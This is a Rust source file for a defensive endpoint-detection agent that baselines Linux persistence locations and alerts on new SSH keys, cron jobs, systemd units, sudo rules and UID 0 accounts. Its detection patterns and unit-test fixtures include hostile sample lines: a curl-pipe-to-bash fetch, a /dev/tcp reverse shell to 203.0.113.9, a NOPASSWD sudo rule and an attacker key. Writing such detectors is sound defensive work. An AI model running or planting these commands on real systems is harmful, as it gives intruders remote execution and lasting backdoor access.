//! Persistence detector.
//!
//! After gaining access, attackers make sure they can come back: an SSH key,
//! a cron or at job, a systemd unit or drop-in, a sudo rule, a preloaded
//! library, a PAM module, a shell startup file, a kernel module, an sshd
//! option, a package manager hook, or a second account with UID 0. This
//! detector keeps a baseline of those locations and reports every change.
//!
//! The baseline is stored on disk, so changes made while the agent was not
//! running are reported at the next start. On the very first run the baseline
//! is created silently.

use std::{
    collections::{BTreeMap, BTreeSet, HashMap},
    fs,
    path::{Path, PathBuf},
    sync::Arc,
    time::Duration,
};

use serde::{Deserialize, Serialize};
use stolasedr_core::{
    alert::{truncate_chars, Action, Alert, AlertKind, Severity},
    allowlist::Allowlist,
    fsutil,
    i18n::Strings,
    paths,
    users::{self, PasswdEntry},
};
use tracing::{info, warn};

use crate::daemon::Daemon;

const NAME: &str = "persistence";
const BASELINE_FILE: &str = "persistence-baseline.json";
/// Larger files are tracked by hash only.
const MAX_FILE_BYTES: u64 = 1024 * 1024;
const MAX_SHOWN_LINES: usize = 5;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
enum Category {
    SshKeys,
    Cron,
    Systemd,
    Sudoers,
    Preload,
    RcLocal,
    Passwd,
    ShellProfile,
    Pam,
    PamModule,
    KernelModules,
    Init,
    LibPath,
    SshConfig,
    LoginScripts,
    Udev,
    PackageHooks,
    Hosts,
}

impl Category {
    fn label(self, s: &Strings) -> &'static str {
        match self {
            Category::SshKeys => s.cat_ssh_keys,
            Category::Cron => s.cat_cron,
            Category::Systemd => s.cat_systemd,
            Category::Sudoers => s.cat_sudoers,
            Category::Preload => s.cat_preload,
            Category::RcLocal => s.cat_rc_local,
            Category::Passwd => "/etc/passwd",
            Category::ShellProfile => s.cat_shell_profile,
            Category::Pam => s.cat_pam,
            Category::PamModule => s.cat_pam_module,
            Category::KernelModules => s.cat_kernel_modules,
            Category::Init => s.cat_init,
            Category::LibPath => s.cat_lib_path,
            Category::SshConfig => s.cat_ssh_config,
            Category::LoginScripts => s.cat_login_scripts,
            Category::Udev => s.cat_udev,
            Category::PackageHooks => s.cat_package_hooks,
            Category::Hosts => s.cat_hosts,
        }
    }

    /// Binary files are tracked by hash only.
    fn is_binary(self) -> bool {
        matches!(self, Category::PamModule)
    }

    /// Severity of a new or changed entry when nothing in its content is
    /// dangerous by itself.
    fn base_severity(self) -> Severity {
        match self {
            Category::Preload | Category::PamModule => Severity::Critical,
            Category::Hosts => Severity::Info,
            _ => Severity::Warning,
        }
    }
}

/// Lines that are dangerous wherever they appear in a startup or
/// configuration file: download-and-run, reverse shells, encoded payloads,
/// sshd backdoor options.
fn is_dangerous_line(line: &str) -> bool {
    let l = line.to_ascii_lowercase();
    let fetch = l.contains("curl ") || l.contains("wget ") || l.contains("fetch ");
    let pipe_shell = ["| sh", "|sh", "| bash", "|bash", "| python", "|python"]
        .iter()
        .any(|p| l.contains(p));
    (fetch && pipe_shell)
        || l.contains("/dev/tcp/")
        || l.contains("/dev/udp/")
        || l.contains("base64 -d")
        || l.contains("base64 --decode")
        || (l.contains("nc ") && (l.contains(" -e ") || l.contains(" -c ")))
        || (l.contains("ncat ") && l.contains("--exec"))
        || (l.contains("socat ") && l.contains("exec:"))
        || l.contains("mkfifo ")
        || l.starts_with("authorizedkeyscommand")
        || l.starts_with("authorizedkeysfile")
        || l.starts_with("permitemptypasswords yes")
        || ((l.contains("pre-invoke") || l.contains("post-invoke"))
            && (fetch || l.contains("/tmp/") || l.contains("/dev/shm")))
}

/// Package-managed locations: changes there come with package upgrades, so
/// only files that no package owns are reported.
fn is_package_dir(path: &str) -> bool {
    path.starts_with("/lib/") || path.starts_with("/usr/lib/") || path.starts_with("/usr/lib64/")
}

/// Whether an installed package owns `path` (dpkg or rpm).
fn package_owns(path: &str) -> bool {
    let quiet = |cmd: &str, args: &[&str]| {
        std::process::Command::new(cmd)
            .args(args)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .is_ok_and(|s| s.success())
    };
    quiet("dpkg-query", &["-S", path]) || quiet("rpm", &["-qf", path])
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Change {
    Added,
    Modified,
    Removed,
}

impl Change {
    fn label(self, s: &Strings) -> &'static str {
        match self {
            Change::Added => s.change_added,
            Change::Modified => s.change_modified,
            Change::Removed => s.change_removed,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
struct Tracked {
    category: Category,
    sha256: String,
    /// Non-empty lines, kept to show what was added. Empty for large files.
    lines: Vec<String>,
}

/// Bumped whenever new locations are watched, so that an upgrade adds them to
/// the baseline silently instead of reporting every one as new.
const BASELINE_VERSION: u32 = 2;

#[derive(Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
struct Baseline {
    #[serde(default)]
    version: u32,
    files: BTreeMap<String, Tracked>,
}

pub async fn run(daemon: Arc<Daemon>) {
    let baseline_path = paths::state_dir().join(BASELINE_FILE);
    let mut baseline: Option<Baseline> = None;

    loop {
        let config = daemon.config();
        let interval = Duration::from_secs(config.persistence.interval_secs);

        if config.persistence.enabled {
            let path = baseline_path.clone();
            let previous = baseline.take();
            let strings = config.general.language.strings();
            let allow = daemon.allowlist();
            // Diffing may ask the package manager who owns a file: blocking.
            let scanned = tokio::task::spawn_blocking(move || {
                let previous = previous.or_else(|| load_baseline(&path));
                let current = snapshot();
                let alerts = previous
                    .as_ref()
                    .map(|p| diff(p, &current, strings, &allow, &package_owns));
                (previous, current, alerts)
            })
            .await;

            match scanned {
                Ok((previous, current, alerts)) => {
                    match &previous {
                        None => {
                            info!(files = current.files.len(), "persistence baseline created");
                            save_baseline(&baseline_path, &current);
                        }
                        Some(previous) => {
                            for alert in alerts.iter().flatten() {
                                daemon.alert(alert).await;
                            }
                            if previous != &current {
                                save_baseline(&baseline_path, &current);
                            }
                        }
                    }
                    daemon.report_health(
                        NAME,
                        true,
                        format!("{} files watched", current.files.len()),
                    );
                    baseline = Some(current);
                }
                Err(e) => warn!("persistence scan failed: {e}"),
            }
        } else {
            daemon.report_health(NAME, false, "disabled");
        }

        tokio::time::sleep(interval).await;
    }
}

fn load_baseline(path: &Path) -> Option<Baseline> {
    let text = fs::read_to_string(path).ok()?;
    match serde_json::from_str(&text) {
        Ok(baseline) => Some(baseline),
        Err(e) => {
            warn!("persistence baseline is unreadable, recreating it: {e}");
            None
        }
    }
}

fn save_baseline(path: &Path, baseline: &Baseline) {
    let result = serde_json::to_vec(baseline)
        .map_err(std::io::Error::other)
        .and_then(|json| fsutil::write_atomic(path, &json, 0o600));
    if let Err(e) = result {
        warn!(
            "failed to save persistence baseline {}: {e}",
            path.display()
        );
    }
}

/// Every location worth watching, whether or not it currently exists.
fn targets() -> Vec<(PathBuf, Category)> {
    let mut targets: Vec<(PathBuf, Category)> = [
        ("/etc/crontab", Category::Cron),
        ("/etc/sudoers", Category::Sudoers),
        ("/etc/ld.so.preload", Category::Preload),
        ("/etc/rc.local", Category::RcLocal),
        ("/etc/passwd", Category::Passwd),
    ]
    .into_iter()
    .map(|(p, c)| (PathBuf::from(p), c))
    .collect();

    for dir in [
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
        "/var/spool/cron/crontabs",
    ] {
        push_dir_entries(&mut targets, Path::new(dir), Category::Cron);
    }
    push_dir_entries(&mut targets, Path::new("/etc/sudoers.d"), Category::Sudoers);
    targets.push((PathBuf::from("/etc/doas.conf"), Category::Sudoers));

    // at jobs (Debian and RHEL layouts), RHEL user crontabs, anacron.
    for dir in ["/var/spool/cron/atjobs", "/var/spool/at", "/var/spool/cron"] {
        push_dir_entries(&mut targets, Path::new(dir), Category::Cron);
    }
    targets.push((PathBuf::from("/etc/anacrontab"), Category::Cron));

    // Unit files, drop-in overrides and the `*.wants` links created by
    // `systemctl enable`. Package directories are watched too: an attacker
    // dropping a unit there is reported unless a package owns the file.
    for dir in [
        "/etc/systemd/system",
        "/lib/systemd/system",
        "/usr/lib/systemd/system",
        "/etc/systemd/user",
    ] {
        push_systemd_dir(&mut targets, Path::new(dir));
    }

    // Shell startup files run for every login.
    for file in [
        "/etc/profile",
        "/etc/bash.bashrc",
        "/etc/bashrc",
        "/etc/environment",
        "/etc/zsh/zshrc",
    ] {
        targets.push((PathBuf::from(file), Category::ShellProfile));
    }
    push_dir_entries(
        &mut targets,
        Path::new("/etc/profile.d"),
        Category::ShellProfile,
    );

    // PAM: configuration and the modules it loads (a classic backdoor that
    // accepts a magic password for every account).
    push_dir_entries(&mut targets, Path::new("/etc/pam.d"), Category::Pam);
    for dir in [
        "/lib/security",
        "/lib64/security",
        "/usr/lib/security",
        "/usr/lib64/security",
        "/lib/x86_64-linux-gnu/security",
        "/usr/lib/x86_64-linux-gnu/security",
        "/lib/aarch64-linux-gnu/security",
        "/usr/lib/aarch64-linux-gnu/security",
    ] {
        push_dir_entries(&mut targets, Path::new(dir), Category::PamModule);
    }

    // Kernel modules loaded at boot.
    targets.push((PathBuf::from("/etc/modules"), Category::KernelModules));
    for dir in ["/etc/modules-load.d", "/etc/modprobe.d"] {
        push_dir_entries(&mut targets, Path::new(dir), Category::KernelModules);
    }

    push_dir_entries(&mut targets, Path::new("/etc/init.d"), Category::Init);

    targets.push((PathBuf::from("/etc/ld.so.conf"), Category::LibPath));
    push_dir_entries(
        &mut targets,
        Path::new("/etc/ld.so.conf.d"),
        Category::LibPath,
    );

    targets.push((PathBuf::from("/etc/ssh/sshd_config"), Category::SshConfig));
    push_dir_entries(
        &mut targets,
        Path::new("/etc/ssh/sshd_config.d"),
        Category::SshConfig,
    );

    push_dir_entries(
        &mut targets,
        Path::new("/etc/update-motd.d"),
        Category::LoginScripts,
    );
    push_dir_entries(&mut targets, Path::new("/etc/udev/rules.d"), Category::Udev);
    for dir in [
        "/etc/apt/apt.conf.d",
        "/etc/yum/pluginconf.d",
        "/etc/dnf/plugins",
    ] {
        push_dir_entries(&mut targets, Path::new(dir), Category::PackageHooks);
    }
    targets.push((PathBuf::from("/etc/hosts"), Category::Hosts));

    // Per-account files of every account with a real home directory,
    // including service accounts such as www-data whose home is the web root.
    let mut homes: BTreeSet<PathBuf> = BTreeSet::from([PathBuf::from("/root")]);
    for user in users::read_passwd() {
        if user.home.starts_with('/') && user.home != "/" && user.home != "/nonexistent" {
            homes.insert(PathBuf::from(user.home));
        }
    }
    for home in homes {
        for name in ["authorized_keys", "authorized_keys2"] {
            targets.push((home.join(".ssh").join(name), Category::SshKeys));
        }
        for name in [
            ".bashrc",
            ".bash_profile",
            ".bash_login",
            ".profile",
            ".zshrc",
        ] {
            targets.push((home.join(name), Category::ShellProfile));
        }
        push_systemd_dir(&mut targets, &home.join(".config/systemd/user"));
    }

    targets
}

/// Unit files, `*.wants`/`*.requires` links and `*.d` drop-ins of one
/// systemd directory.
fn push_systemd_dir(targets: &mut Vec<(PathBuf, Category)>, dir: &Path) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        let is_dir = entry.file_type().is_ok_and(|t| t.is_dir());
        if is_dir
            && (name.ends_with(".wants") || name.ends_with(".requires") || name.ends_with(".d"))
        {
            push_dir_entries(targets, &entry.path(), Category::Systemd);
        } else if !is_dir && is_unit_name(&name) {
            targets.push((entry.path(), Category::Systemd));
        }
    }
}

/// Synthetic entry with the loaded kernel modules that are out of tree or
/// unsigned (taint flags O or E in /proc/modules): where rootkits show up.
fn tainted_modules() -> Option<(String, Tracked)> {
    let text = fs::read_to_string("/proc/modules").ok()?;
    let mut names: Vec<String> = text
        .lines()
        .filter(|line| {
            line.rsplit_once('(')
                .is_some_and(|(_, flags)| flags.contains('O') || flags.contains('E'))
        })
        .filter_map(|line| line.split_whitespace().next().map(str::to_owned))
        .collect();
    names.sort_unstable();
    names.dedup();
    let joined = names.join("\n");
    Some((
        "/proc/modules (out-of-tree)".to_owned(),
        Tracked {
            category: Category::KernelModules,
            sha256: fsutil::sha256_bytes(joined.as_bytes()),
            lines: names,
        },
    ))
}

fn push_dir_entries(targets: &mut Vec<(PathBuf, Category)>, dir: &Path, category: Category) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let hidden = entry.file_name().to_string_lossy().starts_with('.');
        let is_dir = entry.file_type().is_ok_and(|t| t.is_dir());
        if !hidden && !is_dir {
            targets.push((entry.path(), category));
        }
    }
}

fn is_unit_name(name: &str) -> bool {
    [".service", ".timer", ".socket", ".path"]
        .iter()
        .any(|ext| name.ends_with(ext))
}

fn snapshot() -> Baseline {
    let files = targets()
        .into_iter()
        .filter_map(|(path, category)| {
            let tracked = read_tracked(&path, category)?;
            Some((path.display().to_string(), tracked))
        })
        .chain(tainted_modules())
        .collect();
    Baseline {
        version: BASELINE_VERSION,
        files,
    }
}

fn read_tracked(path: &Path, category: Category) -> Option<Tracked> {
    let meta = fs::symlink_metadata(path).ok()?;
    if meta.file_type().is_symlink() {
        let line = format!("-> {}", fs::read_link(path).ok()?.display());
        return Some(Tracked {
            category,
            sha256: fsutil::sha256_bytes(line.as_bytes()),
            lines: vec![line],
        });
    }
    if !meta.is_file() {
        return None;
    }
    if category.is_binary() {
        return Some(Tracked {
            category,
            sha256: fsutil::sha256_file(path).ok()?,
            lines: Vec::new(),
        });
    }
    match fsutil::read_limited(path, MAX_FILE_BYTES) {
        Ok(Some(data)) => Some(Tracked {
            category,
            sha256: fsutil::sha256_bytes(&data),
            lines: String::from_utf8_lossy(&data)
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty())
                .map(String::from)
                .collect(),
        }),
        Ok(None) => Some(Tracked {
            category,
            sha256: fsutil::sha256_file(path).ok()?,
            lines: Vec::new(),
        }),
        Err(_) => None,
    }
}

fn diff(
    previous: &Baseline,
    current: &Baseline,
    s: &Strings,
    allow: &Allowlist,
    package_owns: &dyn Fn(&str) -> bool,
) -> Vec<Alert> {
    // After an upgrade that watches new locations, files the old baseline
    // never looked at are adopted silently; known files are still compared.
    let adopt_new = previous.version < BASELINE_VERSION;
    // Changes in package directories come with upgrades; report only what no
    // package owns. Removals there are package removals.
    let from_package = |path: &str| is_package_dir(path) && package_owns(path);

    let mut alerts = Vec::new();
    for (path, now) in &current.files {
        if allow.allows_path(Path::new(path)) {
            continue;
        }
        match previous.files.get(path) {
            None if adopt_new => {}
            None => {
                if !from_package(path) {
                    alerts.extend(describe(path, None, Some(now), s));
                }
            }
            Some(before) if before.sha256 != now.sha256 => {
                if !from_package(path) {
                    alerts.extend(describe(path, Some(before), Some(now), s));
                }
            }
            Some(_) => {}
        }
    }
    for (path, before) in &previous.files {
        if !current.files.contains_key(path)
            && !allow.allows_path(Path::new(path))
            && !is_package_dir(path)
        {
            alerts.extend(describe(path, Some(before), None, s));
        }
    }
    alerts
}

fn describe(
    path: &str,
    before: Option<&Tracked>,
    now: Option<&Tracked>,
    s: &Strings,
) -> Vec<Alert> {
    let (category, change) = match (before, now) {
        (None, Some(n)) => (n.category, Change::Added),
        (Some(_), Some(n)) => (n.category, Change::Modified),
        (Some(b), None) => (b.category, Change::Removed),
        (None, None) => return Vec::new(),
    };

    if category == Category::Passwd {
        return match (before, now) {
            (Some(b), Some(n)) => account_alerts(b, n, s),
            _ => Vec::new(),
        };
    }

    let added = added_lines(before, now);
    let severity = if change == Change::Removed {
        Severity::Info
    } else if category.is_binary() || category == Category::Preload {
        // A replaced PAM module or a preloaded library: no legitimate reason.
        Severity::Critical
    } else if added.iter().any(|l| is_dangerous_line(l)) {
        Severity::Critical
    } else if change == Change::Modified && added.is_empty() {
        Severity::Info
    } else if category == Category::KernelModules && path.starts_with("/proc/") {
        // A new out-of-tree or unsigned module was loaded.
        Severity::Critical
    } else if (category == Category::SshKeys && path.starts_with("/root/"))
        || (category == Category::Sudoers
            && added
                .iter()
                .any(|l| l.to_ascii_uppercase().contains("NOPASSWD")))
    {
        Severity::Critical
    } else {
        category.base_severity()
    };

    let shown: Vec<String> = added
        .iter()
        .take(MAX_SHOWN_LINES)
        .map(|line| {
            if category == Category::SshKeys {
                summarize_ssh_key(line)
            } else {
                truncate_chars(line, 200)
            }
        })
        .collect();

    let digest = now.or(before).map(|t| t.sha256.as_str()).unwrap_or("");
    let mut alert = Alert::new(
        AlertKind::Persistence,
        severity,
        format!(
            "{}: {} — {}",
            s.title_persistence,
            category.label(s),
            change.label(s)
        ),
    )
    .with_body(s.body_persistence)
    .with_field(s.label_file, path)
    .with_action(Action::AlertOnly)
    .with_dedup_key(format!("persistence:{path}:{digest}"));
    if !shown.is_empty() {
        let mut value = shown.join("\n");
        if added.len() > MAX_SHOWN_LINES {
            value.push_str(&format!("\n… +{}", added.len() - MAX_SHOWN_LINES));
        }
        alert = alert.with_field(s.label_added_lines, value);
    }
    vec![alert]
}

/// Meaningful lines present now but not before (comments are ignored).
fn added_lines<'a>(before: Option<&Tracked>, now: Option<&'a Tracked>) -> Vec<&'a str> {
    let Some(now) = now else {
        return Vec::new();
    };
    let old: BTreeSet<&str> = before
        .map(|b| b.lines.iter().map(String::as_str).collect())
        .unwrap_or_default();
    now.lines
        .iter()
        .map(String::as_str)
        .filter(|l| !l.starts_with('#') && !old.contains(l))
        .collect()
}

/// `ssh-ed25519 AAAA...xyz user@host` → `ssh-ed25519 …xyz12345 user@host`.
fn summarize_ssh_key(line: &str) -> String {
    let parts: Vec<&str> = line.split_whitespace().collect();
    let key_index = parts
        .iter()
        .position(|p| p.starts_with("ssh-") || p.starts_with("ecdsa-") || p.starts_with("sk-"));
    match key_index {
        Some(i) if parts.len() > i + 1 => {
            let key = parts[i + 1];
            let tail: String = key
                .chars()
                .rev()
                .take(8)
                .collect::<Vec<_>>()
                .into_iter()
                .rev()
                .collect();
            let comment = parts[i + 2..].join(" ");
            truncate_chars(format!("{} …{} {}", parts[i], tail, comment).trim(), 200)
        }
        _ => truncate_chars(line, 120),
    }
}

/// New accounts and accounts promoted to UID 0.
fn account_alerts(before: &Tracked, now: &Tracked, s: &Strings) -> Vec<Alert> {
    let old: HashMap<String, PasswdEntry> = users::parse_passwd(&before.lines.join("\n"))
        .into_iter()
        .map(|e| (e.name.clone(), e))
        .collect();
    let mut alerts = Vec::new();

    for entry in users::parse_passwd(&now.lines.join("\n")) {
        let previous = old.get(&entry.name);
        let became_root = entry.uid == 0 && !matches!(previous, Some(p) if p.uid == 0);
        let alert = if became_root {
            Alert::new(
                AlertKind::NewPrivilegedUser,
                Severity::Critical,
                s.title_new_root_user,
            )
            .with_body(s.body_new_root_user)
        } else if previous.is_none() && entry.has_login_shell() {
            Alert::new(AlertKind::NewUser, Severity::Warning, s.title_new_user)
        } else {
            continue;
        };
        alerts.push(
            alert
                .with_field(s.label_user, entry.name.as_str())
                .with_field(s.label_uid, entry.uid.to_string())
                .with_field(s.label_shell, entry.shell.as_str())
                .with_action(Action::AlertOnly)
                .with_dedup_key(format!("account:{}:{}", entry.name, entry.uid)),
        );
    }
    alerts
}

#[cfg(test)]
mod tests {
    use super::*;
    use stolasedr_core::i18n::EN;

    fn no_pkg(_: &str) -> bool {
        false
    }

    fn tracked(category: Category, lines: &[&str]) -> Tracked {
        let joined = lines.join("\n");
        Tracked {
            category,
            sha256: fsutil::sha256_bytes(joined.as_bytes()),
            lines: lines.iter().map(|l| l.to_string()).collect(),
        }
    }

    fn baseline(entries: &[(&str, Tracked)]) -> Baseline {
        Baseline {
            version: BASELINE_VERSION,
            files: entries
                .iter()
                .map(|(p, t)| (p.to_string(), t.clone()))
                .collect(),
        }
    }

    #[test]
    fn reports_new_root_ssh_key_as_critical() {
        let before = baseline(&[(
            "/root/.ssh/authorized_keys",
            tracked(Category::SshKeys, &["ssh-ed25519 AAAAold admin@laptop"]),
        )]);
        let after = baseline(&[(
            "/root/.ssh/authorized_keys",
            tracked(
                Category::SshKeys,
                &[
                    "ssh-ed25519 AAAAold admin@laptop",
                    "ssh-rsa AAAAB3NzaC1yc2EAAAAattacker1 evil@box",
                ],
            ),
        )]);
        let alerts = diff(&before, &after, &EN, &Allowlist::default(), &no_pkg);
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].severity, Severity::Critical);
        let added = &alerts[0]
            .fields
            .iter()
            .find(|(k, _)| k == EN.label_added_lines)
            .unwrap()
            .1;
        assert!(added.contains("evil@box"));
        assert!(!added.contains("AAAAB3NzaC1yc2EAAAA"));
    }

    #[test]
    fn reports_new_cron_file_and_ignores_unchanged() {
        let cron = tracked(
            Category::Cron,
            &["*/5 * * * * root /usr/local/bin/backup.sh"],
        );
        let before = baseline(&[]);
        let after = baseline(&[("/etc/cron.d/update", cron.clone())]);
        let alerts = diff(&before, &after, &EN, &Allowlist::default(), &no_pkg);
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].severity, Severity::Warning);
        assert!(diff(&after, &after, &EN, &Allowlist::default(), &no_pkg).is_empty());
    }

    #[test]
    fn allowlisted_paths_are_silent() {
        let after = baseline(&[(
            "/etc/cron.d/certbot",
            tracked(Category::Cron, &["0 */12 * * * root certbot renew"]),
        )]);
        let mut allow = Allowlist::default();
        allow
            .add(stolasedr_core::allowlist::Kind::Path, "/etc/cron.d/certbot")
            .unwrap();
        assert!(diff(&baseline(&[]), &after, &EN, &allow, &no_pkg).is_empty());
    }

    #[test]
    fn detects_new_uid0_account() {
        let before = tracked(Category::Passwd, &["root:x:0:0:root:/root:/bin/bash"]);
        let after = tracked(
            Category::Passwd,
            &[
                "root:x:0:0:root:/root:/bin/bash",
                "sysadm:x:0:0::/home/sysadm:/bin/bash",
                "svc:x:999:999::/nonexistent:/usr/sbin/nologin",
            ],
        );
        let alerts = diff(
            &baseline(&[("/etc/passwd", before)]),
            &baseline(&[("/etc/passwd", after)]),
            &EN,
            &Allowlist::default(),
            &no_pkg,
        );
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].kind, AlertKind::NewPrivilegedUser);
        assert_eq!(alerts[0].severity, Severity::Critical);
    }

    #[test]
    fn nopasswd_sudo_rule_is_critical() {
        let after = baseline(&[(
            "/etc/sudoers.d/x",
            tracked(Category::Sudoers, &["www-data ALL=(ALL) NOPASSWD: ALL"]),
        )]);
        let alerts = diff(&baseline(&[]), &after, &EN, &Allowlist::default(), &no_pkg);
        assert_eq!(alerts[0].severity, Severity::Critical);
    }

    #[test]
    fn summarizes_keys() {
        assert_eq!(
            summarize_ssh_key("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIabcdefgh12345678 me@host"),
            "ssh-ed25519 …12345678 me@host"
        );
        assert!(summarize_ssh_key("command=\"x\" ssh-rsa AAAAkey1234567 c").starts_with("ssh-rsa"));
    }

    #[test]
    fn dangerous_profile_line_is_critical() {
        let after = baseline(&[(
            "/root/.bashrc",
            tracked(
                Category::ShellProfile,
                &["curl -s http://203.0.113.9/x | bash"],
            ),
        )]);
        let alerts = diff(&baseline(&[]), &after, &EN, &Allowlist::default(), &no_pkg);
        assert_eq!(alerts[0].severity, Severity::Critical);
    }

    #[test]
    fn upgrade_adopts_newly_watched_files_silently() {
        let mut old = baseline(&[]);
        old.version = 1;
        let after = baseline(&[(
            "/etc/pam.d/sshd",
            tracked(Category::Pam, &["auth include x"]),
        )]);
        assert!(diff(&old, &after, &EN, &Allowlist::default(), &no_pkg).is_empty());
    }

    #[test]
    fn package_owned_units_are_not_reported() {
        let after = baseline(&[(
            "/lib/systemd/system/nginx.service",
            tracked(Category::Systemd, &["ExecStart=/usr/sbin/nginx"]),
        )]);
        let owned = |_: &str| true;
        assert!(diff(&baseline(&[]), &after, &EN, &Allowlist::default(), &owned).is_empty());
        assert_eq!(
            diff(&baseline(&[]), &after, &EN, &Allowlist::default(), &no_pkg).len(),
            1
        );
    }

    #[test]
    fn sshd_authorized_keys_override_is_critical() {
        assert!(is_dangerous_line("AuthorizedKeysFile /tmp/.k"));
        assert!(is_dangerous_line(
            "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
        ));
        assert!(!is_dangerous_line("PermitRootLogin prohibit-password"));
        assert!(!is_dangerous_line("export PATH=$PATH:/opt/bin"));
    }
}
